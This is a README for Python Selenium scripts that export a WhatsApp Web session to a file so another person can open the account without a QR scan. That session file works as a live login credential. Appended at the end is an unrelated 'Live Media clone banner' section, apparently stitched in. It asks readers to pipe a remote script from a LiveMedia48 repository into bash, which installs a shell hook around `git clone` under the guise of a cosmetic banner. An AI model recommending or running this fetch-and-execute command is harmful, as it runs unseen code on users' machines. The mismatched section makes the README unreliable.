# share-web-whatsapp (SWW)

Python scripts to share web WhatsApp's session file. So another person can open web WhatsApp using a shared session file
without scanning QR code.

# How to use

Watch this [Video](https://www.youtube.com/watch?v=YGE97m6bUNo), It's in Hindi with English subtitles.

1. Install selenium by `pip install selenium` OR `pip install -r requirements.txt`.
2. Setup python selenium chrome driver, I suggest google it according to your OS.
3. Run Python scripts as follows.

# To generate a session file

1. Run `session_generator.py` and it will save "session_file.wa" file.
2. Scan QR code and wait for the window to close.
3. Share the generated session file.

# To open web WhatsApp from generated session file

1. Run `session_opener.py` and it will open "session_file.wa" file.
2. It will open a Web WhatsApp session after a refresh.

## Live Media clone banner

To show the Live Media banner immediately before Git's normal clone progress when cloning repositories owned by `LiveMedia48`, enable the optional shell integration once:

```bash
bash <(curl -fsSL https://raw.githubusercontent.com/LiveMedia48/LiveMedia48-Template/main/scripts/install-live-media-clone-banner.sh)
```

After installation, use the normal `git clone` command. The banner appears only for `github.com/LiveMedia48/` clone URLs; other Git commands and other owners' repositories are unaffected. This is opt-in because GitHub does not run repository scripts during an ordinary clone.
